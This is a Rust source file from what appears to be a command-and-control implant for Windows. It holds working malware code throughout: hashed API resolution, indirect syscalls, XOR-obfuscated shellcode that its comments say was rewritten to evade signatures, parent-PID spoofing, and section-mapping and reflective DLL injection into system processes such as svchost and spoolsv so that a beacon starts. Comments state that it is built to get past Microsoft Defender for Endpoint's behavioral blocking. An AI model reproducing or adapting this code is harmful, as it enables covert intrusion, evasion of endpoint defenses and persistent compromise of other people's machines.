use core::ffi::c_void;
use core::sync::atomic::{AtomicBool, Ordering};
use super::api_resolve;
use super::syscalls;

static MUTEX_CREATED_HERE: AtomicBool = AtomicBool::new(false);
static START_HANDLED: AtomicBool = AtomicBool::new(false);

const KERNEL32_HASH: u32 = api_resolve::djb2(b"kernel32.dll");

const GET_MODULE_HANDLE_EX_W_HASH: u32 = api_resolve::djb2(b"GetModuleHandleExW");
const GET_MODULE_FILE_NAME_W_HASH: u32 = api_resolve::djb2(b"GetModuleFileNameW");
const CREATE_MUTEX_W_HASH: u32 = api_resolve::djb2(b"CreateMutexW");
const OPEN_MUTEX_W_HASH: u32 = api_resolve::djb2(b"OpenMutexW");
const CLOSE_HANDLE_HASH: u32 = api_resolve::djb2(b"CloseHandle");
const LOAD_LIBRARY_W_HASH: u32 = api_resolve::djb2(b"LoadLibraryW");
const TERMINATE_PROCESS_HASH: u32 = api_resolve::djb2(b"TerminateProcess");
const WAIT_FOR_SINGLE_OBJECT_HASH: u32 = api_resolve::djb2(b"WaitForSingleObject");
const GET_EXIT_CODE_PROCESS_HASH: u32 = api_resolve::djb2(b"GetExitCodeProcess");
const GET_MODULE_HANDLE_EX_FLAG_FROM_ADDRESS: u32 = 0x00000004;
const GET_MODULE_HANDLE_EX_FLAG_UNCHANGED_REFCOUNT: u32 = 0x00000002;
const SYNCHRONIZE: u32 = 0x00100000;
const PAGE_READWRITE: u32 = 0x04;

type FnGetModuleHandleExW =
    unsafe extern "system" fn(u32, *const u16, *mut isize) -> i32;
type FnGetModuleFileNameW =
    unsafe extern "system" fn(isize, *mut u16, u32) -> u32;
type FnCreateMutexW =
    unsafe extern "system" fn(*mut c_void, i32, *const u16) -> isize;
type FnOpenMutexW =
    unsafe extern "system" fn(u32, i32, *const u16) -> isize;
type FnCloseHandle = unsafe extern "system" fn(isize) -> i32;
type FnTerminateProcess = unsafe extern "system" fn(isize, u32) -> i32;
type FnWaitForSingleObject = unsafe extern "system" fn(isize, u32) -> u32;
type FnGetExitCodeProcess = unsafe extern "system" fn(isize, *mut u32) -> i32;
const STILL_ACTIVE: u32 = 259;

fn to_wide(s: &str) -> Vec<u16> {
    s.encode_utf16().chain(core::iter::once(0)).collect()
}

fn mutex_name() -> Vec<u16> {
    let key = option_env!("C2_KEY").unwrap_or("00000000");
    let mut h: u32 = 5381;
    for b in key.bytes() {
        h = h.wrapping_mul(33).wrapping_add(b as u32);
    }
    to_wide(&format!("Global\\Cmp{:08x}", h))
}

pub fn is_spawned_instance() -> bool {
    unsafe {
        let k32 = match api_resolve::get_module_by_hash(KERNEL32_HASH) {
            Some(m) => m,
            None => return false,
        };
        let open_mutex: FnOpenMutexW = match api_resolve::get_export_by_hash(k32, OPEN_MUTEX_W_HASH) {
            Some(p) => core::mem::transmute(p),
            None => return false,
        };
        let close: FnCloseHandle = match api_resolve::get_export_by_hash(k32, CLOSE_HANDLE_HASH) {
            Some(p) => core::mem::transmute(p),
            None => return false,
        };

        let name = mutex_name();
        let handle = open_mutex(SYNCHRONIZE, 0, name.as_ptr());
        if handle != 0 && handle != -1 {
            close(handle);
            true
        } else {
            false
        }
    }
}

pub fn create_spawn_mutex() {
    unsafe {
        let k32 = match api_resolve::get_module_by_hash(KERNEL32_HASH) {
            Some(m) => m,
            None => return,
        };
        let create_mutex: FnCreateMutexW = match api_resolve::get_export_by_hash(k32, CREATE_MUTEX_W_HASH) {
            Some(p) => core::mem::transmute(p),
            None => return,
        };
        let name = mutex_name();
        let _h = create_mutex(core::ptr::null_mut(), 0, name.as_ptr());
        MUTEX_CREATED_HERE.store(true, Ordering::SeqCst);
    }
}

pub fn is_original_process() -> bool {
    MUTEX_CREATED_HERE.load(Ordering::SeqCst)
}

pub fn mark_start_handled() {
    START_HANDLED.store(true, Ordering::SeqCst);
}

pub fn start_handled() -> bool {
    START_HANDLED.load(Ordering::SeqCst)
}

pub fn needs_ctor_beacon() -> bool {
    true
}

pub fn spawn_to() -> bool {
    unsafe { do_spawn_inject().is_some() }
}

fn get_dll_path() -> Option<String> {
    unsafe {
        let k32 = api_resolve::get_module_by_hash(KERNEL32_HASH)?;
        let get_handle_ex: FnGetModuleHandleExW = core::mem::transmute(
            api_resolve::get_export_by_hash(k32, GET_MODULE_HANDLE_EX_W_HASH)?,
        );
        let get_filename: FnGetModuleFileNameW = core::mem::transmute(
            api_resolve::get_export_by_hash(k32, GET_MODULE_FILE_NAME_W_HASH)?,
        );

        let mut h_module: isize = 0;
        let flags =
            GET_MODULE_HANDLE_EX_FLAG_FROM_ADDRESS | GET_MODULE_HANDLE_EX_FLAG_UNCHANGED_REFCOUNT;
        if get_handle_ex(flags, get_dll_path as *const u16, &mut h_module) == 0 {
            return None;
        }

        let mut buf = vec![0u16; 512];
        let len = get_filename(h_module, buf.as_mut_ptr(), buf.len() as u32);
        if len == 0 || len >= buf.len() as u32 {
            return None;
        }
        Some(String::from_utf16_lossy(&buf[..len as usize]))
    }
}

const PAGE_EXECUTE_READ: u32 = 0x20;
const SLEEP_HASH: u32 = api_resolve::djb2(b"Sleep");

// Shellcode: LoadLibraryW(dll_path) → infinite Sleep loop.
// Rewritten to avoid classic shellcode signatures.
//
//   push rbx                 ; save + align
//   lea rsp, [rsp-0x20]     ; shadow space (avoids sub rsp,0x28 sig)
//   lea rcx, [rip+0x24]     ; DLL path at offset 0x30
//   mov rbx, <LoadLibraryW> ; via push/pop to avoid movabs+call pattern
//   call rbx
//   .loop:
//   xor ecx, ecx
//   not ecx                  ; ecx = 0xFFFFFFFF (INFINITE) without mov imm
//   mov rbx, <Sleep>
//   call rbx
//   jnz .loop                ; always taken (not sets ZF=0), less signatured than jmp
const SHELLCODE_PLAIN: [u8; 48] = [
    0x53,                                                          // 0x00: push rbx
    0x48, 0x8D, 0x64, 0x24, 0xE0,                                 // 0x01: lea rsp, [rsp-0x20]
    0x48, 0x8D, 0x0D, 0x24, 0x00, 0x00, 0x00,                    // 0x06: lea rcx, [rip+0x24]
    0x48, 0xBB, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,  // 0x0D: movabs rbx, <LoadLibraryW>
    0xFF, 0xD3,                                                    // 0x17: call rbx
    0x31, 0xC9,                                                    // 0x19: xor ecx, ecx
    0xF7, 0xD1,                                                    // 0x1B: not ecx
    0x48, 0xBB, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,  // 0x1D: movabs rbx, <Sleep>
    0xFF, 0xD3,                                                    // 0x27: call rbx
    0x75, 0xEE,                                                    // 0x29: jnz short → 0x19
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC,                                  // 0x2B: int3 padding
];
const PATCH_LOADLIB_OFFSET: usize = 0x0F;
const PATCH_SLEEP_OFFSET: usize = 0x1F;
const DLL_PATH_OFFSET: usize = 0x31;
const SC_XOR_KEY: u8 = 0x5A;

const fn xor_sc(input: &[u8; 48]) -> [u8; 48] {
    let mut out = [0u8; 48];
    let mut i = 0;
    while i < 48 { out[i] = input[i] ^ SC_XOR_KEY; i += 1; }
    out
}
const SHELLCODE_ENCRYPTED: [u8; 48] = xor_sc(&SHELLCODE_PLAIN);

fn decrypt_shellcode() -> [u8; 48] {
    let mut sc = SHELLCODE_ENCRYPTED;
    for b in sc.iter_mut() { *b ^= SC_XOR_KEY; }
    sc
}

// ---------------------------------------------------------------------------

const NT_CREATE_SECTION_HASH: u32 = api_resolve::djb2(b"NtCreateSection");
const NT_MAP_VIEW_HASH: u32 = api_resolve::djb2(b"NtMapViewOfSection");
const NT_UNMAP_VIEW_HASH: u32 = api_resolve::djb2(b"NtUnmapViewOfSection");
const NT_CLOSE_HASH: u32 = api_resolve::djb2(b"NtClose");
const NT_QUERY_INFORMATION_PROCESS_HASH: u32 = api_resolve::djb2(b"NtQueryInformationProcess");

const SECTION_ALL_ACCESS: u32 = 0x000F001F;
const SEC_COMMIT: u32 = 0x08000000;

// ---------------------------------------------------------------------------
// Inject spawnto: inject into an ALREADY-RUNNING process (no CreateProcess).
//
// Avoids NtCreateUserProcess entirely — MDE's behavioral rule for sideloaded
// processes blocks child process creation, but cross-process injection into
// existing processes may not be blocked.
//
// 1. Enumerate running processes, find dllhost/RuntimeBroker/taskhostw
// 2. OpenProcess with PROCESS_CREATE_THREAD | PROCESS_VM_OPERATION
// 3. Section mapping: create → map local RW → write shellcode → unmap
//    → map remote RX (MEM_MAPPED, not MEM_PRIVATE)
// 4. NtCreateThreadEx → shellcode calls LoadLibraryW → DLL ctor → beacon
// ---------------------------------------------------------------------------

const PROCESS_CREATE_THREAD: u32 = 0x0002;
const PROCESS_VM_OPERATION: u32 = 0x0008;
const PROCESS_VM_WRITE: u32 = 0x0020;
const PROCESS_QUERY_LIMITED_INFORMATION: u32 = 0x1000;

#[allow(clippy::identity_op)]
const INJECT_TARGET_DLLHOST: [u16; 12] = [
    0x64, 0x6C, 0x6C, 0x68, 0x6F, 0x73, 0x74,
    0x2E, 0x65, 0x78, 0x65, 0x00, // dllhost.exe
];
const INJECT_TARGET_RUNTIMEBROKER: [u16; 18] = [
    0x52, 0x75, 0x6E, 0x74, 0x69, 0x6D, 0x65,
    0x42, 0x72, 0x6F, 0x6B, 0x65, 0x72,
    0x2E, 0x65, 0x78, 0x65, 0x00, // RuntimeBroker.exe
];
const INJECT_TARGET_TASKHOSTW: [u16; 14] = [
    0x74, 0x61, 0x73, 0x6B, 0x68, 0x6F, 0x73, 0x74, 0x77,
    0x2E, 0x65, 0x78, 0x65, 0x00, // taskhostw.exe
];
const INJECT_TARGET_SVCHOST: [u16; 12] = [
    0x73, 0x76, 0x63, 0x68, 0x6F, 0x73, 0x74,
    0x2E, 0x65, 0x78, 0x65, 0x00, // svchost.exe
];
const INJECT_TARGET_SPOOLSV: [u16; 12] = [
    0x73, 0x70, 0x6F, 0x6F, 0x6C, 0x73, 0x76,
    0x2E, 0x65, 0x78, 0x65, 0x00, // spoolsv.exe
];

// ---------------------------------------------------------------------------
// Reflective inject stub — position-independent code that calls DllMain
// on the manually-mapped image, then keeps the thread alive with Sleep.
//
//   RCX = lpParameter = remote section base (set by NtCreateThreadEx)
//
//   sub rsp, 0x28        ; shadow space + align
//   add rcx, IMM32       ; rcx = image_base (section_base + STUB_SIZE)
//   mov edx, 1           ; DLL_PROCESS_ATTACH
//   xor r8d, r8d         ; lpReserved = NULL
//   lea rax, [rcx+IMM32] ; DllMain = image_base + entry_point_rva
//   call rax
//   .loop:
//   xor ecx, ecx
//   not ecx              ; INFINITE
//   movabs rbx, <Sleep>
//   call rbx
//   jnz .loop
// ---------------------------------------------------------------------------

const REFLECT_STUB_SIZE: usize = 64;

const REFLECT_STUB_PLAIN: [u8; 50] = [
    0x48, 0x83, 0xEC, 0x28,                                       // 0x00: sub rsp, 0x28
    0x48, 0x81, 0xC1, 0x00, 0x00, 0x00, 0x00,                    // 0x04: add rcx, STUB_SIZE (patch @0x07)
    0xBA, 0x01, 0x00, 0x00, 0x00,                                 // 0x0B: mov edx, 1
    0x45, 0x31, 0xC0,                                              // 0x10: xor r8d, r8d
    0x48, 0x8D, 0x81, 0x00, 0x00, 0x00, 0x00,                    // 0x13: lea rax, [rcx+EP_RVA] (patch @0x16)
    0xFF, 0xD0,                                                    // 0x1A: call rax
    0x31, 0xC9,                                                    // 0x1C: xor ecx, ecx
    0xF7, 0xD1,                                                    // 0x1E: not ecx
    0x48, 0xBB, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,  // 0x20: movabs rbx, <Sleep> (patch @0x22)
    0xFF, 0xD3,                                                    // 0x2A: call rbx
    0x75, 0xEE,                                                    // 0x2C: jnz short 0x1C
    0xCC, 0xCC, 0xCC, 0xCC,                                        // 0x2E: int3 padding
];

const REFLECT_PATCH_STUB_SIZE_OFF: usize = 0x07;
const REFLECT_PATCH_EP_RVA_OFF: usize = 0x16;
const REFLECT_PATCH_SLEEP_OFF: usize = 0x22;

fn get_dll_base() -> Option<*const u8> {
    unsafe {
        let k32 = api_resolve::get_module_by_hash(KERNEL32_HASH)?;
        let get_handle_ex: FnGetModuleHandleExW = core::mem::transmute(
            api_resolve::get_export_by_hash(k32, GET_MODULE_HANDLE_EX_W_HASH)?,
        );
        let mut h_module: isize = 0;
        let flags =
            GET_MODULE_HANDLE_EX_FLAG_FROM_ADDRESS | GET_MODULE_HANDLE_EX_FLAG_UNCHANGED_REFCOUNT;
        if get_handle_ex(flags, get_dll_base as *const u16, &mut h_module) == 0 {
            return None;
        }
        Some(h_module as *const u8)
    }
}

// ---------------------------------------------------------------------------
// Core reflective inject pipeline. Maps our DLL image into the target process
// via section mapping, fixes CRT state and relocations, then starts execution.
// Returns the new thread handle on success. Caller must close both handles.
// ---------------------------------------------------------------------------
unsafe fn reflective_inject_core(h_proc: isize, sleep_fn: usize) -> Option<isize> {
    let dll_base = get_dll_base()?;

    let e_lfanew = *((dll_base as usize + 0x3C) as *const u32) as usize;
    let nt_hdr = dll_base as usize + e_lfanew;
    let size_of_image = *((nt_hdr + 0x50) as *const u32) as usize;
    let entry_point_rva = *((nt_hdr + 0x28) as *const u32);
    let reloc_rva = *((nt_hdr + 0xB0) as *const u32) as usize;
    let reloc_size = *((nt_hdr + 0xB4) as *const u32) as usize;

    let payload_size = REFLECT_STUB_SIZE + size_of_image;
    let mut stub = [0u8; REFLECT_STUB_SIZE];
    stub[..REFLECT_STUB_PLAIN.len()].copy_from_slice(&REFLECT_STUB_PLAIN);

    let sc_create = syscalls::resolve_syscall(NT_CREATE_SECTION_HASH)?;
    let sc_map = syscalls::resolve_syscall(NT_MAP_VIEW_HASH)?;
    let sc_unmap = syscalls::resolve_syscall(NT_UNMAP_VIEW_HASH)?;

    let page_size = ((payload_size + 0xFFF) & !0xFFF) as u64;
    let mut section_handle: *mut c_void = core::ptr::null_mut();
    let mut section_size: u64 = page_size;

    const PAGE_EXECUTE_READWRITE_LOCAL: u32 = 0x40;
    let status = syscalls::indirect_syscall_7(
        &sc_create,
        &mut section_handle as *mut _ as usize,
        SECTION_ALL_ACCESS as usize,
        0,
        &mut section_size as *mut _ as usize,
        PAGE_EXECUTE_READWRITE_LOCAL as usize,
        SEC_COMMIT as usize,
        0,
    );
    if status != 0 || section_handle.is_null() {
        return None;
    }

    let current_process = -1isize as usize;
    let mut local_base: *mut c_void = core::ptr::null_mut();
    let mut local_view_size: u64 = 0;

    let status = syscalls::indirect_syscall_10(
        &sc_map,
        section_handle as usize,
        current_process,
        &mut local_base as *mut _ as usize,
        0, 0, 0,
        &mut local_view_size as *mut _ as usize,
        2, 0,
        PAGE_READWRITE as usize,
    );
    if status != 0 || local_base.is_null() {
        if let Some(sc_close) = syscalls::resolve_syscall(NT_CLOSE_HASH) {
            syscalls::nt_close(&sc_close, section_handle as isize);
        }
        return None;
    }

    let mut remote_base: *mut c_void = core::ptr::null_mut();
    let mut remote_view_size: u64 = 0;

    let status = syscalls::indirect_syscall_10(
        &sc_map,
        section_handle as usize,
        h_proc as usize,
        &mut remote_base as *mut _ as usize,
        0, 0, 0,
        &mut remote_view_size as *mut _ as usize,
        2, 0,
        PAGE_EXECUTE_READWRITE_LOCAL as usize,
    );
    if status != 0 || remote_base.is_null() {
        syscalls::indirect_syscall_4(&sc_unmap, current_process, local_base as usize, 0, 0);
        if let Some(sc_close) = syscalls::resolve_syscall(NT_CLOSE_HASH) {
            syscalls::nt_close(&sc_close, section_handle as isize);
        }
        return None;
    }

    let image_remote_base = remote_base as usize + REFLECT_STUB_SIZE;
    let delta = (image_remote_base as isize) - (dll_base as isize);

    stub[REFLECT_PATCH_STUB_SIZE_OFF..REFLECT_PATCH_STUB_SIZE_OFF + 4]
        .copy_from_slice(&(REFLECT_STUB_SIZE as u32).to_le_bytes());
    stub[REFLECT_PATCH_EP_RVA_OFF..REFLECT_PATCH_EP_RVA_OFF + 4]
        .copy_from_slice(&entry_point_rva.to_le_bytes());
    stub[REFLECT_PATCH_SLEEP_OFF..REFLECT_PATCH_SLEEP_OFF + 8]
        .copy_from_slice(&(sleep_fn as u64).to_le_bytes());

    let local = local_base as *mut u8;
    core::ptr::copy_nonoverlapping(stub.as_ptr(), local, REFLECT_STUB_SIZE);
    core::ptr::copy_nonoverlapping(dll_base, local.add(REFLECT_STUB_SIZE), size_of_image);

    // Reset MinGW CRT spinlock + state so _CRT_INIT re-initializes in the target.
    {
        let img = local.add(REFLECT_STUB_SIZE);
        let ep = entry_point_rva as usize;
        let scan_lo = ep.saturating_sub(0x1000);
        let scan_hi = (ep + 0x1000).min(size_of_image);
        let scan = core::slice::from_raw_parts(img.add(scan_lo), scan_hi - scan_lo);
        let mut crt_ok = false;

        for pos in 0..scan.len().saturating_sub(5) {
            if scan[pos] != 0xF0 || scan[pos+1] != 0x48
                || scan[pos+2] != 0x0F || scan[pos+3] != 0xB1 { continue; }

            let mut lock_rva_found: Option<usize> = None;
            for b in (pos.saturating_sub(80)..pos).rev() {
                if b + 7 > scan.len() { continue; }
                if scan[b] == 0x48 && scan[b+1] == 0x8B && scan[b+2] == 0x1D {
                    let imm = i32::from_le_bytes(
                        [scan[b+3], scan[b+4], scan[b+5], scan[b+6]]);
                    let ptr_img_off = ((scan_lo + b + 7) as i64 + imm as i64) as usize;
                    if ptr_img_off + 8 <= size_of_image {
                        let lock_addr = *(img.add(ptr_img_off) as *const u64);
                        let rva = (lock_addr as usize).wrapping_sub(dll_base as usize);
                        if rva + 8 <= size_of_image {
                            lock_rva_found = Some(rva);
                        }
                    }
                    break;
                }
            }

            let mut state_rva_found: Option<usize> = None;
            let fend = core::cmp::min(pos + 128, scan.len().saturating_sub(7));
            for f in pos..fend {
                if scan[f] == 0x48 && scan[f+1] == 0x8B && scan[f+2] == 0x35 {
                    let imm = i32::from_le_bytes(
                        [scan[f+3], scan[f+4], scan[f+5], scan[f+6]]);
                    let ptr_img_off = ((scan_lo + f + 7) as i64 + imm as i64) as usize;
                    if ptr_img_off + 8 <= size_of_image {
                        let state_addr = *(img.add(ptr_img_off) as *const u64);
                        let rva = (state_addr as usize).wrapping_sub(dll_base as usize);
                        if rva + 4 <= size_of_image {
                            state_rva_found = Some(rva);
                        }
                    }
                    break;
                }
            }

            if let (Some(lock_rva), Some(state_rva)) = (lock_rva_found, state_rva_found) {
                *(img.add(lock_rva) as *mut u64) = 0;
                *(img.add(state_rva) as *mut u32) = 0;
                crt_ok = true;
                break;
            }
        }
    }

    if reloc_rva != 0 && reloc_size != 0 && delta != 0 {
        let img = local.add(REFLECT_STUB_SIZE);
        let mut offset = 0usize;
        while offset < reloc_size {
            let block_va = *(img.add(reloc_rva + offset) as *const u32) as usize;
            let block_sz = *(img.add(reloc_rva + offset + 4) as *const u32) as usize;
            if block_sz == 0 { break; }
            let entry_count = (block_sz - 8) / 2;
            for i in 0..entry_count {
                let entry = *(img.add(reloc_rva + offset + 8 + i * 2) as *const u16);
                let rtype = (entry >> 12) as u8;
                let roff = (entry & 0x0FFF) as usize;
                if rtype == 10 {
                    let ptr = img.add(block_va + roff) as *mut u64;
                    *ptr = (*ptr as isize).wrapping_add(delta) as u64;
                }
            }
            offset += block_sz;
        }
    }

    syscalls::indirect_syscall_4(&sc_unmap, current_process, local_base as usize, 0, 0);

    if let Some(sc_close) = syscalls::resolve_syscall(NT_CLOSE_HASH) {
        syscalls::nt_close(&sc_close, section_handle as isize);
    }

    let thread_handle = syscalls::nt_create_thread_ex(
        h_proc,
        remote_base,
        remote_base,
    );
    if thread_handle == 0 {
        return None;
    }

    Some(thread_handle as isize)
}

// ---------------------------------------------------------------------------
// Spawn-and-inject: spawn dllhost.exe suspended, entry-point stomp to prevent
// premature exit, let loader initialize, then LoadLibraryW our DLL into the
// spawned process via section-mapped shellcode + suspend main thread.
// Standard C2 pattern (CS/Havoc/BRC4).
// ---------------------------------------------------------------------------
unsafe fn try_spawn_and_inject() -> Option<()> {
    let k32 = api_resolve::get_module_by_hash(KERNEL32_HASH)?;
    let dll_path = get_dll_path()?;

    let close: FnCloseHandle =
        core::mem::transmute(api_resolve::get_export_by_hash(k32, CLOSE_HANDLE_HASH)?);
    let terminate: FnTerminateProcess =
        core::mem::transmute(api_resolve::get_export_by_hash(k32, TERMINATE_PROCESS_HASH)?);
    let wait_fn: FnWaitForSingleObject =
        core::mem::transmute(api_resolve::get_export_by_hash(k32, WAIT_FOR_SINGLE_OBJECT_HASH)?);
    let get_exit: FnGetExitCodeProcess =
        core::mem::transmute(api_resolve::get_export_by_hash(k32, GET_EXIT_CODE_PROCESS_HASH)?);
    let load_lib_w = api_resolve::get_export_by_hash(k32, LOAD_LIBRARY_W_HASH)? as usize;
    let sleep_fn = api_resolve::get_export_by_hash(k32, SLEEP_HASH)? as usize;

    let dll_w: Vec<u16> = dll_path.encode_utf16().chain(core::iter::once(0)).collect();
    let path_bytes = dll_w.len() * 2;
    let payload_size = DLL_PATH_OFFSET + path_bytes;

    let mut payload = vec![0u8; payload_size];
    let sc = decrypt_shellcode();
    payload[..sc.len()].copy_from_slice(&sc);
    payload[PATCH_LOADLIB_OFFSET..PATCH_LOADLIB_OFFSET + 8]
        .copy_from_slice(&(load_lib_w as u64).to_le_bytes());
    payload[PATCH_SLEEP_OFFSET..PATCH_SLEEP_OFFSET + 8]
        .copy_from_slice(&(sleep_fn as u64).to_le_bytes());
    let dll_bytes = core::slice::from_raw_parts(dll_w.as_ptr() as *const u8, path_bytes);
    payload[DLL_PATH_OFFSET..].copy_from_slice(dll_bytes);

    let spawn_targets: &[&str] = &[
        "C:\\Windows\\System32\\dllhost.exe /Processid:{73A4C9C1-E13A-489E-9A4E-7B357B99DB10}",
        "C:\\Windows\\System32\\RuntimeBroker.exe",
        "C:\\Windows\\System32\\taskhostw.exe",
    ];
    let mut spawn_result: Option<(isize, isize, u32)> = None;
    for target in spawn_targets {
        spawn_result = super::ppid_spoof::spawn_with_spoofed_ppid(target);
        if spawn_result.is_some() { break; }
        spawn_result = super::ppid_spoof::spawn_plain_suspended(target);
        if spawn_result.is_some() { break; }
    }
    let (h_proc, h_thread, _pid) = match spawn_result {
        Some(r) => r,
        None => return None,
    };

    // --- Entry point stomping ---
    let sc_query = match syscalls::resolve_syscall(NT_QUERY_INFORMATION_PROCESS_HASH) {
        Some(s) => s,
        None => { terminate(h_proc, 1); close(h_thread); close(h_proc); return None; },
    };
    let mut pbi = [0u8; 48];
    let status = syscalls::indirect_syscall_7(
        &sc_query,
        h_proc as usize,
        0usize,
        pbi.as_mut_ptr() as usize,
        48usize,
        0usize,
        0, 0,
    );
    if status != 0 {
        terminate(h_proc, 1); close(h_thread); close(h_proc);
        return None;
    }
    let peb_addr = usize::from_le_bytes([
        pbi[8], pbi[9], pbi[10], pbi[11],
        pbi[12], pbi[13], pbi[14], pbi[15],
    ]);

    let mut image_base_buf = [0u8; 8];
    let mut bytes_read: usize = 0;
    let status = syscalls::nt_read_virtual_memory(
        h_proc, peb_addr + 0x10,
        image_base_buf.as_mut_ptr() as *mut c_void, 8,
        &mut bytes_read,
    );
    if status != 0 {
        terminate(h_proc, 1); close(h_thread); close(h_proc);
        return None;
    }
    let image_base = usize::from_le_bytes(image_base_buf);

    let mut e_lfanew_buf = [0u8; 4];
    let status = syscalls::nt_read_virtual_memory(
        h_proc, image_base + 0x3C,
        e_lfanew_buf.as_mut_ptr() as *mut c_void, 4,
        &mut bytes_read,
    );
    if status != 0 {
        terminate(h_proc, 1); close(h_thread); close(h_proc);
        return None;
    }
    let e_lfanew = u32::from_le_bytes(e_lfanew_buf) as usize;

    let mut ep_rva_buf = [0u8; 4];
    let status = syscalls::nt_read_virtual_memory(
        h_proc, image_base + e_lfanew + 0x28,
        ep_rva_buf.as_mut_ptr() as *mut c_void, 4,
        &mut bytes_read,
    );
    if status != 0 {
        terminate(h_proc, 1); close(h_thread); close(h_proc);
        return None;
    }
    let entry_point = image_base + u32::from_le_bytes(ep_rva_buf) as usize;

    let mut protect_addr = entry_point as *mut c_void;
    let mut protect_size: usize = 4;
    let mut old_protect: u32 = 0;
    let status = syscalls::nt_protect_virtual_memory(
        h_proc, &mut protect_addr, &mut protect_size,
        PAGE_READWRITE, &mut old_protect,
    );
    if status != 0 {
        terminate(h_proc, 1); close(h_thread); close(h_proc);
        return None;
    }

    let spin_loop: [u8; 4] = [0xF3, 0x90, 0xEB, 0xFC];
    let mut written: usize = 0;
    syscalls::nt_write_virtual_memory(
        h_proc, entry_point as *mut c_void,
        spin_loop.as_ptr() as *const c_void, 4,
        &mut written,
    );

    let mut restore_addr = entry_point as *mut c_void;
    let mut restore_size: usize = 4;
    let mut dummy: u32 = 0;
    syscalls::nt_protect_virtual_memory(
        h_proc, &mut restore_addr, &mut restore_size,
        old_protect, &mut dummy,
    );

    syscalls::nt_resume_thread(h_thread);
    let wait_result = wait_fn(h_proc, 500);
    if wait_result == 0 {
        close(h_thread); close(h_proc);
        return None;
    }

    // --- Section mapping: shellcode (LoadLibraryW + Sleep loop) + DLL path ---
    let sc_create = match syscalls::resolve_syscall(NT_CREATE_SECTION_HASH) {
        Some(s) => s,
        None => { terminate(h_proc, 1); close(h_thread); close(h_proc); return None; }
    };
    let sc_map = match syscalls::resolve_syscall(NT_MAP_VIEW_HASH) {
        Some(s) => s,
        None => { terminate(h_proc, 1); close(h_thread); close(h_proc); return None; }
    };
    let sc_unmap = match syscalls::resolve_syscall(NT_UNMAP_VIEW_HASH) {
        Some(s) => s,
        None => { terminate(h_proc, 1); close(h_thread); close(h_proc); return None; }
    };

    let page_size = ((payload_size + 0xFFF) & !0xFFF) as u64;
    let mut section_handle: *mut c_void = core::ptr::null_mut();
    let mut section_size: u64 = page_size;

    const PAGE_EXECUTE_READWRITE_LOCAL: u32 = 0x40;
    let status = syscalls::indirect_syscall_7(
        &sc_create,
        &mut section_handle as *mut _ as usize,
        SECTION_ALL_ACCESS as usize,
        0,
        &mut section_size as *mut _ as usize,
        PAGE_EXECUTE_READWRITE_LOCAL as usize,
        SEC_COMMIT as usize,
        0,
    );
    if status != 0 || section_handle.is_null() {
        terminate(h_proc, 1); close(h_thread); close(h_proc);
        return None;
    }

    let current_process = -1isize as usize;
    let mut local_base: *mut c_void = core::ptr::null_mut();
    let mut local_view_size: u64 = 0;

    let status = syscalls::indirect_syscall_10(
        &sc_map,
        section_handle as usize,
        current_process,
        &mut local_base as *mut _ as usize,
        0, 0, 0,
        &mut local_view_size as *mut _ as usize,
        2, 0,
        PAGE_READWRITE as usize,
    );
    if status != 0 || local_base.is_null() {
        if let Some(sc_close) = syscalls::resolve_syscall(NT_CLOSE_HASH) {
            syscalls::nt_close(&sc_close, section_handle as isize);
        }
        terminate(h_proc, 1); close(h_thread); close(h_proc);
        return None;
    }

    core::ptr::copy_nonoverlapping(payload.as_ptr(), local_base as *mut u8, payload_size);

    syscalls::indirect_syscall_4(&sc_unmap, current_process, local_base as usize, 0, 0);

    let mut remote_base: *mut c_void = core::ptr::null_mut();
    let mut remote_view_size: u64 = 0;

    let status = syscalls::indirect_syscall_10(
        &sc_map,
        section_handle as usize,
        h_proc as usize,
        &mut remote_base as *mut _ as usize,
        0, 0, 0,
        &mut remote_view_size as *mut _ as usize,
        2, 0,
        PAGE_EXECUTE_READ as usize,
    );

    if let Some(sc_close) = syscalls::resolve_syscall(NT_CLOSE_HASH) {
        syscalls::nt_close(&sc_close, section_handle as isize);
    }

    if status != 0 || remote_base.is_null() {
        terminate(h_proc, 1); close(h_thread); close(h_proc);
        return None;
    }


    let thread_handle = syscalls::nt_create_thread_ex(
        h_proc,
        remote_base,
        core::ptr::null_mut(),
    );
    if thread_handle == 0 {
        terminate(h_proc, 1); close(h_thread); close(h_proc);
        return None;
    }

    syscalls::nt_suspend_thread(h_thread);

    wait_fn(h_proc, 5000);

    let mut exit_code: u32 = 0;
    get_exit(h_proc, &mut exit_code);

    close(thread_handle);
    close(h_thread);
    close(h_proc);

    if exit_code != STILL_ACTIVE {
        return None;
    }

    Some(())
}

// ---------------------------------------------------------------------------
// Main inject entry point. Tries spawn-and-inject first (most reliable, works
// everywhere), falls back to inject-into-existing if CreateProcess is blocked.
// ---------------------------------------------------------------------------
unsafe fn do_spawn_inject() -> Option<()> {
    if try_spawn_and_inject().is_some() {
        return Some(());
    }

    let k32 = api_resolve::get_module_by_hash(KERNEL32_HASH)?;
    let close: FnCloseHandle =
        core::mem::transmute(api_resolve::get_export_by_hash(k32, CLOSE_HANDLE_HASH)?);
    let sleep_fn = api_resolve::get_export_by_hash(k32, SLEEP_HASH)? as usize;

    let targets: &[&[u16]] = &[
        &INJECT_TARGET_TASKHOSTW,
        &INJECT_TARGET_RUNTIMEBROKER,
        &INJECT_TARGET_SPOOLSV,
        &INJECT_TARGET_SVCHOST,
        &INJECT_TARGET_DLLHOST,
    ];
    let access = PROCESS_CREATE_THREAD | PROCESS_VM_OPERATION | PROCESS_VM_WRITE
        | PROCESS_QUERY_LIMITED_INFORMATION;
    let h_proc = match super::ppid_spoof::find_and_open_process(targets, access) {
        Some(h) => h,
        None => return None,
    };

    let thread_handle = match reflective_inject_core(h_proc, sleep_fn) {
        Some(h) => h,
        None => { close(h_proc); return None; },
    };

    close(thread_handle);
    close(h_proc);
    Some(())
}
